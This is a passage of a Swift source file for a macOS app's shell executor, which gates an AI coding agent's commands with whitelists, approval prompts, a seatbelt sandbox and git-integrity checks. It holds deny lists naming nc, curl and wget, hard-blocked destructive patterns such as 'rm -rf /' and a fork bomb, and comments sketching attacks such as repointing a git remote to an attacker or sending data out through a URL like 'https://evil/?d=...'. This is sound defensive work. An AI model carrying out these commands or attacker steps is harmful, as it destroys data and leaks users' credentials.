//
//  ShellExecutor.swift
//  Ari
//
//  Shell command execution with whitelist-based approval (macOS only).
//  Uses NSUserUnixTask to run commands outside the App Sandbox via a helper
//  script in ~/Library/Application Scripts/<bundle-id>/. Falls back to
//  in-sandbox Process execution if the helper isn't installed.
//

import Foundation

#if os(macOS)
import AppKit

class ShellExecutor {
    let workingDirectory: URL

    private static let whitelistKey = "CodeSession_WhitelistedCommands"
    private static let dangerousKey = "CodeSession_DangerousCommands"

    /// Commands that are always safe to run without approval (user-configurable, persisted)
    var whitelistedCommands: Set<String> {
        didSet {
            UserDefaults.standard.set(Array(whitelistedCommands).sorted(), forKey: Self.whitelistKey)
        }
    }

    /// Command patterns the user has explicitly approved (persisted)
    var approvedPatterns: [String] {
        didSet {
            UserDefaults.standard.set(approvedPatterns, forKey: "CodeSession_ApprovedPatterns")
        }
    }

    /// Commands that always require per-invocation approval (user-configurable, persisted)
    var dangerousCommands: Set<String> {
        didSet {
            UserDefaults.standard.set(Array(dangerousCommands).sorted(), forKey: Self.dangerousKey)
        }
    }

    /// Default dangerous commands — always require per-invocation approval
    static let defaultDangerousCommands: Set<String> = [
        "rm", "sudo", "chmod", "chown", "kill", "killall",
        "curl", "wget", "ssh", "scp", "rsync",
        "mv", "dd", "mkfs", "fdisk",
        "open", "osascript", "launchctl",
        "nc", "telnet", "nmap", "netcat",
        "shred", "truncate"
    ]

    /// Patterns that are ALWAYS blocked regardless of approval — too dangerous to ever run.
    static let hardBlockedPatterns: [String] = [
        "rm -rf /",
        "rm -rf /*",
        "sudo rm -rf",
        ":(){ :|:& };:",
        "mkfs.",
        "dd if=/dev/"
    ]

    /// Whether a failed command was stopped by the seatbelt's git protection: stderr says "not permitted" or that the
    /// config file could not be written, and names a `.git` path (or a `git` command wrote config).
    static func isGitSandboxDenial(stderr: String, command: String) -> Bool {
        let low = stderr.lowercased()
        guard low.contains("not permitted") || low.contains("could not write config file") else { return false }
        return low.contains(".git") || (command.lowercased().contains("git ") && low.contains("config"))
    }

    /// Check if a command matches a hard-blocked pattern. Returns the reason or nil.
    static func isHardBlocked(_ command: String) -> String? {
        let trimmed = command.trimmingCharacters(in: .whitespaces)
        for pattern in hardBlockedPatterns {
            if trimmed.contains(pattern) {
                return "Command contains hard-blocked pattern '\(pattern)' which could cause catastrophic damage"
            }
        }
        return nil
    }

    /// Commands that are inherently read-only/safe and can be auto-approved
    static let autoApproveReadOnlyCommands: Set<String> = [
        "ls", "cat", "head", "tail", "wc", "file", "which", "pwd", "echo",
        "find", "grep", "rg", "ag", "diff", "sort", "uniq", "tr", "cut",
        "date", "type", "less", "more"
    ]

    /// Git read-only commands (prefix match)
    static let autoApproveGitReadPrefixes: [String] = [
        "git status", "git log", "git diff", "git branch", "git show",
        "git remote", "git tag", "git stash list"
    ]

    /// Version/info commands (prefix match)
    static let autoApproveVersionPrefixes: [String] = [
        "swift --version", "swift -version", "node --version", "node -v",
        "python --version", "python3 --version", "cargo --version",
        "go version", "npm --version", "npm -v", "npx --version",
        "ruby --version", "java --version", "javac --version",
        "rustc --version", "dotnet --version"
    ]

    /// Binaries whose danger is in their flags: a flag spelled through a quote,
    /// a variable or a glob that matches a file the agent created (`-ex?c`) must
    /// not slip past the flag checks below.
    private static let flagSensitiveBinaries: Set<String> = ["find", "sort", "uniq", "rg", "ag", "file", "git", "diff"]

    /// Check if a command is inherently safe (read-only) and can be auto-approved
    func isSafeReadOnlyCommand(_ command: String) -> Bool {
        let trimmed = command.trimmingCharacters(in: .whitespaces)
        // Judged on the words the program receives (quotes and backslashes
        // removed), not on the raw text: `git log '--output=x'` is `git log --output=x`.
        guard let words = ShellWords.split(trimmed), let first = words.first else { return false }
        let binary = first.text
        let args = words.dropFirst().map(\.text)
        if Self.flagSensitiveBinaries.contains(binary), words.contains(where: \.mayBecomeFlag) { return false }

        // `env` is not read-only: bare, it prints every exported secret (GITHUB_TOKEN, AWS_*) and the output goes to
        // the model; with arguments it runs a program. Never auto-approved.
        if binary == "env" || binary == "printenv" || binary == "set" || binary == "export" || binary == "declare" || binary == "typeset" { return false }
        // `find` can run or delete things through its actions.
        if binary == "find" {
            let actions: Set<String> = ["-exec", "-execdir", "-ok", "-okdir", "-delete", "-fprint", "-fprint0", "-fprintf", "-fls"]
            if args.contains(where: { actions.contains($0) }) { return false }
        }
        if Self.autoApproveReadOnlyCommands.contains(binary) {
            return !Self.readOnlyCommandHasSideEffects(binary: binary, command: trimmed)
        }
        for prefix in Self.autoApproveGitReadPrefixes {
            let p = prefix.split(separator: " ").map(String.init)
            if words.count >= p.count, zip(words.map(\.text), p).allSatisfy({ $0 == $1 }) {
                // Round 10: `git status` and `git diff` run `core.fsmonitor`, textconv, filter and pager programs named in the
                // repository's own config. A folder that arrived with a `.git` of that kind (archive, shared drive) makes even
                // these reads a program launch, so they are held for approval there.
                if GitIntegrity.discoveredConfigRunsPrograms(directory: currentWorkingDirectory.path, root: workingDirectory.path) { return false }
                // Round 13 (workspace trust): the parser above is defence in depth; the decision is whether a person trusted this folder's git layout.
                if !WorkspaceTrust.isTrusted(root: WorkspaceSeatbelt.realPath(workingDirectory.path)) { return false }
                // Round 14: `git status`/`git diff` follow gitlinks into nested repositories and start a git there that reads THEIR config and
                // attributes, which the layout fingerprint does not cover; with submodules registered, a person approves the command.
                if WorkspaceTrust.hasSubmodules(root: WorkspaceSeatbelt.realPath(workingDirectory.path)) { return false }
                // Round 11: `git show HEAD:.env` / `git show :.env` / `git show <rev>:keys/id_rsa` print the committed blob raw (no
                // `diff --git` header for the output filter to recognise), so the credential check is on the `<rev>:<path>` operand.
                if args.contains(where: { Self.gitRevisionPathNamesCredential($0) }) { return false }
                return !Self.gitReadCommandHasSideEffects(trimmed)
            }
        }
        for prefix in Self.autoApproveVersionPrefixes {
            let p = prefix.split(separator: " ").map(String.init)
            if words.count >= p.count, zip(words.map(\.text), p).allSatisfy({ $0 == $1 }) { return true }
        }
        return false
    }

    /// An operand `<rev>:<path>` or `:<path>` whose path is a credential file.
    static func gitRevisionPathNamesCredential(_ word: String) -> Bool {
        guard !word.hasPrefix("-"), !word.contains("://"), let colon = word.firstIndex(of: ":") else { return false }
        let path = String(word[word.index(after: colon)...])
        return !path.isEmpty && (ToolSafetyVerifier.isSensitiveCredentialPath(path) || ToolSafetyVerifier.isSensitiveCredentialPath("/" + path))
    }

    /// Whether any of these words is a long option that `dangerous` (full
    /// spellings, `--name`) may be abbreviated to: getopt_long and git's option
    /// parser accept any unambiguous prefix, so `sort --out=x` is `--output=x`.
    private static func hasLongOption(_ flags: [String], abbreviating dangerous: [String]) -> Bool {
        flags.contains { f in
            guard f.hasPrefix("--"), f.count >= 4 else { return false }
            let name = f.split(separator: "=", maxSplits: 1).first.map(String.init) ?? f
            return dangerous.contains { $0.hasPrefix(name) || name.hasPrefix($0) }
        }
    }

    /// Commands on the read-only list that still write a file or run another
    /// program when given the right flag. `sort -o ~/.zprofile notes.txt`
    /// would write an attacker-chosen line into a shell startup file,
    /// `rg --pre ./x` runs `./x` on every file, `uniq in out` writes `out`.
    static func readOnlyCommandHasSideEffects(binary: String, command: String) -> Bool {
        guard let parsed = ShellWords.split(command) else { return true }
        let words = parsed.map(\.text)
        let flags = Array(words.dropFirst().filter { $0.hasPrefix("-") })
        let positional = words.dropFirst().filter { !$0.hasPrefix("-") }
        switch binary {
        case "sort":
            // -o FILE, -oFILE, clustered (-ro FILE), --output=FILE, --compress-program=CMD
            return flags.contains { f in
                if f.hasPrefix("--") { return false }
                return f.dropFirst().contains("o")
            } || hasLongOption(flags, abbreviating: ["--output", "--compress-program", "--files0-from"])
        case "uniq":
            return positional.count > 1
        case "rg", "ag":
            return hasLongOption(flags, abbreviating: ["--pre", "--hostname-bin", "--pager"])
        case "file":
            return flags.contains { $0 == "-C" } || hasLongOption(flags, abbreviating: ["--compile"])
        case "less", "more":
            // Interactive pagers: `!cmd`, `v` and LESSOPEN-style hooks. Never
            // an unattended read.
            return true
        default:
            return false
        }
    }

    /// `git branch/tag/remote` list when bare, but also create, delete and
    /// repoint (`git remote set-url origin <attacker>` then push); `--output`
    /// writes a file; `--ext-diff`/`--textconv` run configured programs.
    static func gitReadCommandHasSideEffects(_ command: String) -> Bool {
        guard let parsed = ShellWords.split(command) else { return true }
        let words = parsed.map(\.text)
        guard words.count >= 2 else { return false }
        let tail = Array(words.dropFirst(2))
        if hasLongOption(tail.filter { $0.hasPrefix("--") },
                         abbreviating: ["--output", "--ext-diff", "--textconv", "--exec-path", "--open-files-in-pager"]) { return true }
        let rest = tail
        func base(_ t: String) -> String { t.components(separatedBy: "=")[0] }
        /// A listing invocation: only listing flags, and positional arguments
        /// (patterns, commits) only when a listing flag says what they are for.
        func isListing(flags: Set<String>, listModes: Set<String>) -> Bool {
            let hasListMode = rest.contains { listModes.contains(base($0)) }
            for t in rest {
                if t.hasPrefix("-") {
                    if !flags.contains(base(t)) { return false }
                } else if !hasListMode {
                    return false
                }
            }
            return true
        }
        switch words[1] {
        case "branch":
            let modes: Set<String> = ["-l", "--list", "--contains", "--no-contains", "--merged", "--no-merged", "--points-at"]
            let flags = modes.union(["-a", "--all", "-r", "--remotes", "-v", "-vv", "--verbose", "--show-current",
                                     "--sort", "--format", "--color", "--no-color", "--column", "--no-column"])
            return !isListing(flags: flags, listModes: modes)
        case "tag":
            let modes: Set<String> = ["-l", "--list", "-n", "--contains", "--no-contains", "--merged", "--no-merged", "--points-at"]
            let flags = modes.union(["--sort", "--format", "--color", "--no-color", "--column", "--no-column"])
            return !isListing(flags: flags, listModes: modes)
        case "remote":
            // `git remote show <url>` queries that URL over the network, so the URL itself can
            // carry data out (`show https://evil/?d=...`): only a configured remote NAME is a read.
            if rest.first == "show" {
                return rest.dropFirst().contains { $0.contains(":") || $0.contains("/") || $0.contains("@") }
            }
            return !(rest.isEmpty || rest == ["-v"] || rest == ["--verbose"] || rest.first == "get-url")
        default:
            return false
        }
    }

    /// Default safe commands
    static let defaultWhitelist: Set<String> = [
        "ls", "cat", "find", "grep", "rg", "ag",
        "wc", "head", "tail", "diff", "file", "which",
        "git", "pwd", "echo", "env", "date",
        "swift", "swiftc", "xcodebuild",
        "npm", "npx", "node", "python", "python3",
        "pip", "pip3", "cargo", "go", "make",
        "sed", "awk", "sort", "uniq", "tr", "cut",
        "mkdir", "touch", "cp"
    ]

    struct CommandResult {
        let command: String
        let exitCode: Int32
        let stdout: String
        let stderr: String
        let duration: TimeInterval
    }

    struct NeedsApprovalError: LocalizedError {
        let command: String
        let binaryName: String

        var errorDescription: String? {
            "Command '\(binaryName)' requires approval before execution"
        }
    }

    /// Error indicating the helper script needs to be installed for unsandboxed execution
    struct HelperNotInstalledError: LocalizedError {
        var errorDescription: String? {
            "Shell helper not installed. Use 'Setup Shell Access' in the code session menu to enable full shell command support."
        }
    }

    /// Tracked working directory — persists across sequential commands (starts at workspace root)
    private(set) var currentWorkingDirectory: URL

    /// Active sandboxed Process (if any) — used to support Cancel from the Terminal panel.
    private var activeProcess: Process?
    private var cancelRequested: Bool = false

    init(workingDirectory: URL) {
        self.workingDirectory = workingDirectory
        self.currentWorkingDirectory = workingDirectory

        // Load persisted whitelist or use defaults
        if let saved = UserDefaults.standard.stringArray(forKey: Self.whitelistKey) {
            self.whitelistedCommands = Set(saved)
        } else {
            self.whitelistedCommands = Self.defaultWhitelist
        }

        // Load persisted dangerous list or use defaults
        if let saved = UserDefaults.standard.stringArray(forKey: Self.dangerousKey) {
            self.dangerousCommands = Set(saved)
        } else {
            self.dangerousCommands = Self.defaultDangerousCommands
        }

        self.approvedPatterns = UserDefaults.standard.stringArray(forKey: "CodeSession_ApprovedPatterns") ?? []
    }

    /// Best-effort cancel of the in-flight command (Process only; NSUserUnixTask cannot be killed).
    func cancelCurrentCommand() {
        cancelRequested = true
        activeProcess?.terminate()
    }

    /// Reset working directory to workspace root (call on conversation switch)
    func resetWorkingDirectory() {
        currentWorkingDirectory = workingDirectory
    }

    // MARK: - Output Truncation

    /// Truncate long output using head+tail strategy — shows beginning and end with middle summary.
    static func truncateOutput(_ output: String, headTailThreshold: Int = 30000) -> String {
        guard output.count > headTailThreshold else { return output }

        let halfSize = 15000
        let head = String(output.prefix(halfSize))
        let tail = String(output.suffix(halfSize))

        let totalChars = output.count
        let totalLines = output.components(separatedBy: "\n").count
        let headLines = head.components(separatedBy: "\n").count
        let tailLines = tail.components(separatedBy: "\n").count
        let omittedLines = max(0, totalLines - headLines - tailLines)

        return head
            + "\n\n... [Truncated: showing first and last \(halfSize) chars of \(totalChars) total. ~\(omittedLines) lines omitted.] ...\n\n"
            + tail
    }

    // MARK: - Command Parsing

    /// Extract the binary name from a command string
    private func extractBinaryName(_ command: String) -> String {
        let trimmed = command.trimmingCharacters(in: .whitespaces)

        // Handle env prefix
        var cmd = trimmed
        if cmd.hasPrefix("env ") {
            cmd = String(cmd.dropFirst(4)).trimmingCharacters(in: .whitespaces)
        }

        // Handle variable assignments (VAR=val cmd)
        while let eqRange = cmd.range(of: "="),
              let spaceRange = cmd.range(of: " "),
              eqRange.lowerBound < spaceRange.lowerBound {
            cmd = String(cmd[spaceRange.upperBound...]).trimmingCharacters(in: .whitespaces)
        }

        // Get first word
        return cmd.components(separatedBy: .whitespaces).first ?? cmd
    }

    /// Check if a command needs user approval
    func needsApproval(_ command: String) -> Bool {
        let binary = extractBinaryName(command)

        // Dangerous commands always need approval
        if dangerousCommands.contains(binary) {
            return true
        }

        // Check whitelist
        if whitelistedCommands.contains(binary) {
            return false
        }

        // Check approved patterns
        for pattern in approvedPatterns {
            if command.contains(pattern) || binary == pattern {
                return false
            }
        }

        // Unknown commands need approval
        return true
    }

    /// Add a command/pattern to the approved list
    func approve(_ pattern: String) {
        if !approvedPatterns.contains(pattern) {
            approvedPatterns.append(pattern)
        }
    }

    /// Add a binary to the whitelist
    func whitelistCommand(_ binary: String) {
        whitelistedCommands.insert(binary)
    }

    // MARK: - Helper Script (Unsandboxed Execution via NSUserUnixTask)

    /// Bump when the helper script body changes so existing installs re-prompt.
    /// v1 used `exec "$@"` after receiving a single command string → multi-word
    /// commands (e.g. `ls -la`) failed as a missing binary named "ls -la".
    /// v2 ran `zsh -l`, which only sources ~/.zprofile — Homebrew's
    /// `brew shellenv` line commonly lives in ~/.zshrc (interactive only), and
    /// users whose login shell is bash/fish never got their PATH at all.
    /// v3 resolves PATH from the user's *real* login shell run interactively
    /// (exactly what Terminal.app sees), and adds `term.sh`, a PTY-backed
    /// interactive shell for the Terminal sidebar.
    static let helperVersionMarker = "Ari Shell Helper v4"

    /// Shared prelude for both helper scripts. Resolves the user's login shell
    /// and the PATH an interactive login shell would have, so Homebrew, nvm,
    /// pyenv, cargo, etc. are visible exactly as they are in Terminal.app.
    ///
    /// The interactive probe is cached for 10 minutes (`<Application Scripts>/.ari-shell-path.<uid>`)
    /// because spawning an interactive login shell costs 100–500ms with heavy rc files.
    private static let helperPrelude = """
    unset ANTHROPIC_API_KEY OPENAI_API_KEY GROK_API_KEY GOOGLE_API_KEY GEMINI_API_KEY 2>/dev/null

    # The user's login shell as configured in Directory Services (what Terminal.app launches).
    ARI_USER_SHELL="$(dscl . -read "/Users/$(id -un)" UserShell 2>/dev/null | awk '{print $2}')"
    [ -x "$ARI_USER_SHELL" ] || ARI_USER_SHELL="${SHELL:-/bin/zsh}"
    export SHELL="$ARI_USER_SHELL"

    # PATH as an *interactive login* shell sees it (sources .zprofile AND .zshrc / .bash_profile+.bashrc / fish config).
    # The cache lives next to this script, in the Application Scripts folder: a place a confined command cannot
    # write (the profile allows only the workspace and temp folders). A cache in $TMPDIR let a confined command plant
    # the PATH every later UNCONFINED helper run uses, or a symlink at the predictable `.tmp` name that the next run
    # overwrote with `>`. The temp file is created with mktemp and the cache is only used when it is a regular file
    # owned by this user.
    ARI_PATH_CACHE="$(dirname "$0")/.ari-shell-path.$(id -u)"
    if [ -z "$(find "$ARI_PATH_CACHE" -mmin -10 2>/dev/null)" ]; then
      case "$(basename "$ARI_USER_SHELL")" in
        fish) ARI_PROBE='string join : $PATH' ;;
        *)    ARI_PROBE='printf "%s" "$PATH"' ;;
      esac
      ARI_PATH_TMP="$(mktemp "$ARI_PATH_CACHE.XXXXXX" 2>/dev/null)"
      if [ -n "$ARI_PATH_TMP" ]; then
        "$ARI_USER_SHELL" -ilc "$ARI_PROBE" </dev/null >"$ARI_PATH_TMP" 2>/dev/null \\
          && mv -f "$ARI_PATH_TMP" "$ARI_PATH_CACHE" || rm -f "$ARI_PATH_TMP"
      fi
    fi
    if [ -f "$ARI_PATH_CACHE" ] && [ ! -L "$ARI_PATH_CACHE" ] && [ -O "$ARI_PATH_CACHE" ]; then
      ARI_RESOLVED_PATH="$(cat "$ARI_PATH_CACHE" 2>/dev/null | tr -d '\\n')"
    else
      ARI_RESOLVED_PATH=""
    fi
    [ -n "$ARI_RESOLVED_PATH" ] && export PATH="$ARI_RESOLVED_PATH"

    # Belt and braces: common tool prefixes even if the rc files never export them.
    for ARI_DIR in /opt/homebrew/bin /opt/homebrew/sbin /usr/local/bin /usr/local/sbin "$HOME/.local/bin" "$HOME/.cargo/bin"; do
      [ -d "$ARI_DIR" ] || continue
      case ":$PATH:" in *":$ARI_DIR:"*) ;; *) PATH="$PATH:$ARI_DIR" ;; esac
    done
    export PATH
    export LANG="${LANG:-en_US.UTF-8}"
    """

    /// One-shot command helper (`exec.sh`) — runs outside the App Sandbox via NSUserUnixTask.
    ///
    /// Call site always passes two arguments: working directory + full command
    /// string. Commands come from the agent in POSIX/zsh syntax, so they always
    /// run under zsh (not fish) — but with the PATH/env of the user's real shell.
    private static let helperScriptContent = """
    #!/bin/zsh
    # \(helperVersionMarker)
    # Runs outside the App Sandbox via NSUserUnixTask
    # Arguments: <working_directory> <command_string>

    \(helperPrelude)

    WORKDIR="$1"
    CMD="$2"

    if [[ -z "$WORKDIR" || -z "$CMD" ]]; then
      echo "Ari Shell Helper: usage: exec.sh <working_directory> <command>" >&2
      exit 2
    fi

    cd "$WORKDIR" 2>/dev/null || { echo "Ari Shell Helper: failed to cd to: $WORKDIR" >&2; exit 1; }
    export ARI_WORKSPACE="$WORKDIR"
    export TERM="${TERM:-xterm-256color}"

    # Single-string command from Ari — need a shell for multi-word / pipelines.
    exec /bin/zsh -lc "$CMD"
    """

    /// Interactive PTY terminal helper (`term.sh`) — a *real* terminal session.
    ///
    /// `script(1)` allocates a pseudo-terminal and runs the user's login shell
    /// interactively inside it (prompt, colors, job control, full-screen apps),
    /// relaying raw bytes over the stdin/stdout pipes NSUserUnixTask gives us.
    /// Ari renders those bytes with a VT emulator. Window-size changes arrive
    /// on a control FIFO as `COLS ROWS` lines; a watcher applies them with
    /// `stty` on the slave tty, which raises SIGWINCH in the shell like a real
    /// terminal resize. `kill` on the FIFO tears the session down.
    ///
    /// Arguments: <working_directory> <control_fifo> <cols> <rows>
    private static let terminalHelperScriptContent = """
    #!/bin/zsh
    # \(helperVersionMarker)
    # PTY terminal session — runs outside the App Sandbox via NSUserUnixTask
    # Arguments: <working_directory> <control_fifo> <cols> <rows>

    \(helperPrelude)

    WORKDIR="$1"
    CTL="$2"
    COLS="${3:-80}"
    ROWS="${4:-24}"

    if [[ -z "$WORKDIR" ]]; then
      echo "Ari Terminal Helper: usage: term.sh <working_directory> <control_fifo> <cols> <rows>" >&2
      exit 2
    fi
    cd "$WORKDIR" 2>/dev/null || { echo "Ari Terminal Helper: failed to cd to: $WORKDIR" >&2; exit 1; }

    export ARI_WORKSPACE="$WORKDIR"
    export ARI_TERMINAL=1
    export TERM="xterm-256color"
    export COLORTERM="truecolor"
    export TERM_PROGRAM="Ari"
    export COLUMNS="$COLS"
    export LINES="$ROWS"
    ARI_TTYFILE="$(mktemp "${TMPDIR:-/tmp}/ari-tty.XXXXXX")"
    export ARI_TTYFILE

    # Resize watcher: each line on the FIFO is "COLS ROWS" (or "kill").
    WATCHER=""
    if [[ -n "$CTL" && -p "$CTL" ]]; then
      (
        while [[ -p "$CTL" ]]; do
          if read -r c r < "$CTL"; then
            [[ "$c" == "kill" ]] && { pkill -TERM -P $$ 2>/dev/null; break; }
            t="$(cat "$ARI_TTYFILE" 2>/dev/null)"
            if [[ -n "$t" && -n "$c" && -n "$r" ]]; then
              stty cols "$c" rows "$r" < "$t" 2>/dev/null
            fi
          else
            sleep 0.2
          fi
        done
      ) &
      WATCHER=$!
    fi

    # Inner zsh records its tty, applies the initial size, then becomes the user's login shell.
    /usr/bin/script -q -F /dev/null /bin/zsh -c 'printf "%s" "$TTY" > "$ARI_TTYFILE"; stty cols "$COLUMNS" rows "$LINES" 2>/dev/null; unset COLUMNS LINES; exec "$SHELL" -il'
    EC=$?

    [[ -n "$WATCHER" ]] && kill "$WATCHER" 2>/dev/null
    rm -f "$ARI_TTYFILE"
    exit $EC
    """

    /// `term.sh` without its shebang — for running the same PTY session as an
    /// in-sandbox `zsh -c` Process when the Shell Helper is not installed.
    static var terminalHelperScriptBody: String {
        var lines = terminalHelperScriptContent.components(separatedBy: "\n")
        if lines.first?.hasPrefix("#!") == true { lines.removeFirst() }
        return lines.joined(separator: "\n")
    }

    /// URL of the Application Scripts directory for this app
    static var applicationScriptsDirectory: URL? {
        try? FileManager.default.url(
            for: .applicationScriptsDirectory,
            in: .userDomainMask,
            appropriateFor: nil,
            create: false
        )
    }

    /// URL of the one-shot helper script
    static var helperScriptURL: URL? {
        applicationScriptsDirectory?.appendingPathComponent("exec.sh")
    }

    /// URL of the PTY terminal helper script
    static var terminalHelperScriptURL: URL? {
        applicationScriptsDirectory?.appendingPathComponent("term.sh")
    }

    private static func fileIsCurrentHelper(_ url: URL?) -> Bool {
        guard let url,
              FileManager.default.fileExists(atPath: url.path),
              let content = try? String(contentsOf: url, encoding: .utf8),
              content.contains(helperVersionMarker) else {
            return false
        }
        return true
    }

    /// Check if the unsandboxed helper scripts are installed **and** current.
    static var isHelperInstalled: Bool {
        fileIsCurrentHelper(helperScriptURL) && fileIsCurrentHelper(terminalHelperScriptURL)
    }

    /// True when the PTY terminal helper specifically is ready.
    static var isTerminalHelperInstalled: Bool {
        fileIsCurrentHelper(terminalHelperScriptURL)
    }

    /// True when an older broken helper exists and should be reinstalled.
    static var helperNeedsUpgrade: Bool {
        guard let url = helperScriptURL,
              FileManager.default.fileExists(atPath: url.path) else {
            return false
        }
        // exec.sh present but stale, or term.sh (new in v3) missing/stale.
        return !isHelperInstalled
    }

    /// Write both helper scripts into `targetDir` with executable permissions.
    private static func writeHelperScripts(into targetDir: URL) throws {
        let files: [(String, String)] = [
            ("exec.sh", helperScriptContent),
            ("term.sh", terminalHelperScriptContent)
        ]
        for (name, content) in files {
            let url = targetDir.appendingPathComponent(name)
            try content.write(to: url, atomically: true, encoding: .utf8)
            try FileManager.default.setAttributes([.posixPermissions: 0o755], ofItemAtPath: url.path)
        }
    }

    /// Install the helper script. Presents an NSOpenPanel for the user to grant
    /// write access to the Application Scripts folder (one-time setup).
    @MainActor
    static func installHelper() async throws {
        // Get or create the Application Scripts directory path
        let scriptsDir: URL
        do {
            scriptsDir = try FileManager.default.url(
                for: .applicationScriptsDirectory,
                in: .userDomainMask,
                appropriateFor: nil,
                create: true
            )
        } catch {
            // If we can't even get the path, create it manually
            let bundleId = Bundle.main.bundleIdentifier ?? "com.blaineam.Ari"
            let home = FileManager.default.homeDirectoryForCurrentUser
            scriptsDir = home
                .appendingPathComponent("Library/Application Scripts")
                .appendingPathComponent(bundleId)
        }

        let panel = NSOpenPanel()
        panel.title = helperNeedsUpgrade ? "Update Shell Helper" : "Setup Shell Helper"
        // Numbered instructions — this is the only dialog many users ever see.
        panel.message = """
        Ari needs a one-time Shell Helper so Terminal and agent shell commands work (macOS App Sandbox blocks normal shells).

        Steps:
        1. Leave this folder selected (Application Scripts → this app). Do not pick Documents or Desktop.
        2. Click “\(helperNeedsUpgrade ? "Update" : "Open")” / Grant Access.
        3. Ari installs exec.sh here. You only do this once (or when updating).

        Folder:
        \(scriptsDir.path)
        """
        panel.prompt = helperNeedsUpgrade ? "Update" : "Open"
        panel.canChooseDirectories = true
        panel.canChooseFiles = false
        panel.allowsMultipleSelection = false
        panel.directoryURL = scriptsDir
        panel.canCreateDirectories = true

        let response = await withCheckedContinuation { continuation in
            panel.begin { response in
                continuation.resume(returning: response)
            }
        }

        guard response == .OK, let selectedURL = panel.url else {
            throw CancellationError()
        }

        // Prefer writing into the real Application Scripts directory. If the
        // user selected a parent folder, append the bundle id.
        let bundleId = Bundle.main.bundleIdentifier ?? "com.blaineam.Ari"
        let targetDir: URL
        if selectedURL.lastPathComponent == bundleId
            || selectedURL.path == scriptsDir.path {
            targetDir = selectedURL
        } else if selectedURL.lastPathComponent == "Application Scripts" {
            targetDir = selectedURL.appendingPathComponent(bundleId, isDirectory: true)
            try? FileManager.default.createDirectory(at: targetDir, withIntermediateDirectories: true)
        } else {
            targetDir = selectedURL
        }

        try writeHelperScripts(into: targetDir)

        print("✅ [ShellExecutor] Helper scripts installed in: \(targetDir.path) (\(helperVersionMarker))")
    }

    // MARK: - Execution

    /// Stream callback: chunk text + whether it came from stderr.
    typealias OutputHandler = @Sendable (String, _ isStderr: Bool) -> Void

    /// Execute a shell command with timeout under the current sandbox policy.
    ///
    /// Under macOS **App Sandbox**, nested `sandbox-exec` often breaks even
    /// `echo hello`. Prefer the Application Scripts helper (runs *outside*
    /// the App Sandbox) whenever it is installed — including Local Strict for
    /// reliability — then fall back to plain Process (no nested seatbelt).
    /// When `onOutput` is provided, stdout/stderr chunks stream live.
    func execute(
        command: String,
        timeout: TimeInterval = 30,
        skipApproval: Bool = false,
        confined: Bool = true,
        onOutput: OutputHandler? = nil
    ) async throws -> CommandResult {
        cancelRequested = false

        // Hard-block check — never execute these regardless of approval
        if let reason = Self.isHardBlocked(command) {
            onOutput?("[BLOCKED] \(reason)\n", true)
            return CommandResult(command: command, exitCode: -1, stdout: "", stderr: "[BLOCKED] \(reason)", duration: 0)
        }

        // A write through an expansion that could spell a startup/LaunchAgent/ssh/git-config path
        // (`cp x ~/.zsh$9rc`): never run, approved or not.
        if let reason = ShellPathAudit.persistenceExpansionBlock(command) {
            onOutput?("[BLOCKED] \(reason)\n", true)
            return CommandResult(command: command, exitCode: -1, stdout: "", stderr: "[BLOCKED] \(reason)", duration: 0)
        }

        // Escape attempts via absolute paths outside workspace (best-effort static check)
        if let escape = Self.detectWorkspaceEscape(command: command, workspace: workingDirectory.path) {
            onOutput?("[BLOCKED] \(escape)\n", true)
            return CommandResult(command: command, exitCode: -1, stdout: "", stderr: "[BLOCKED] \(escape)", duration: 0)
        }

        // Security check (can be skipped for internal diagnostics calls)
        if !skipApproval && needsApproval(command) {
            throw NeedsApprovalError(command: command, binaryName: extractBinaryName(command))
        }

        // Best-effort helper upgrade (old v1 eval "$@" installs)
        await Self.tryUpgradeHelperInPlace()

        // The OS-level boundary. In Local Sandbox mode every agent command runs under the seatbelt
        // profile (writes only to the workspace and temp, no credential or home reads, no LaunchServices
        // or launchd). Extended mode is unconfined by design; the user's own typed commands are the
        // user's. The static scanners above are only a first line: this is what actually holds.
        let mode = await MainActor.run { CodeSessionSandboxPolicy.mode }
        let seatbelt = confined && mode == .localStrict
        let root = Self.rootForProfile(workingDirectory)

        // Round 10: snapshot the git internals of the workspace so anything a confined command planted for a later UNCONFINED git
        // run (fsmonitor, hooks, redirects) is detected and set aside afterwards, whatever the seatbelt rules missed.
        let gitBefore: GitIntegrity.Snapshot? = seatbelt ? await Task.detached(priority: .userInitiated) { GitIntegrity.snapshot(root: root) }.value : nil
        let commandStart = Date()

        var result: CommandResult
        do {
        // Prefer helper whenever present — App Sandbox makes Process shells fragile.
        if Self.isHelperInstalled {
            do {
                var toRun = command
                if seatbelt {
                    guard let wrapped = WorkspaceSeatbelt.helperWrappedCommand(workspaceRoot: root, command: command) else {
                        // No sandbox-exec: refuse rather than run unconfined in a mode that promises confinement.
                        let msg = "[BLOCKED] Local Sandbox needs /usr/bin/sandbox-exec, which is missing. Switch to Extended mode to run unconfined."
                        onOutput?(msg + "\n", true)
                        return CommandResult(command: command, exitCode: -1, stdout: "", stderr: msg, duration: 0)
                    }
                    toRun = wrapped
                    onOutput?("[shell: helper, confined by seatbelt to the workspace]\n", false)
                } else {
                    onOutput?("[shell: helper — outside App Sandbox, UNCONFINED]\n", false)
                    if confined { toRun = WorkspaceSeatbelt.gitHardeningPrelude + command }
                }
                result = try await executeUnsandboxed(command: toRun, displayCommand: command, timeout: timeout, onOutput: onOutput)
            } catch let error where !(error is HelperNotInstalledError) {
                // The helper started the command (or tried to): it timed out or failed while running. Running it a second
                // time through Process would repeat any side effect that was approved once (git push, a deploy script)
                // while the first copy, which NSUserUnixTask cannot kill, keeps running.
                throw error
            } catch {
                print("⚠️ [ShellExecutor] Helper failed: \(error.localizedDescription), falling back to Process…")
                onOutput?("[shell: process fallback after helper error]\n", true)
                result = try await executeLocalSandbox(command: command, timeout: timeout, seatbelt: seatbelt, agent: confined, onOutput: onOutput)
            }
        } else {
            onOutput?("[shell: process (install Shell Helper for reliable CLI)]\n", false)
            result = try await executeLocalSandbox(command: command, timeout: timeout, seatbelt: seatbelt, agent: confined, onOutput: onOutput)
        }
        } catch {
            // Round 11: a timeout, a cancel or any other error still gets the integrity check (the helper's task cannot be killed, so a
            // command that plants something and then sleeps past the timeout used to be scanned never).
            if let before = gitBefore { _ = await Self.checkGitIntegrity(root: root, before: before, since: commandStart, onOutput: onOutput) }
            throw error
        }

        if let before = gitBefore {
            let note = await Self.checkGitIntegrity(root: root, before: before, since: commandStart, onOutput: onOutput)
            if !note.isEmpty {
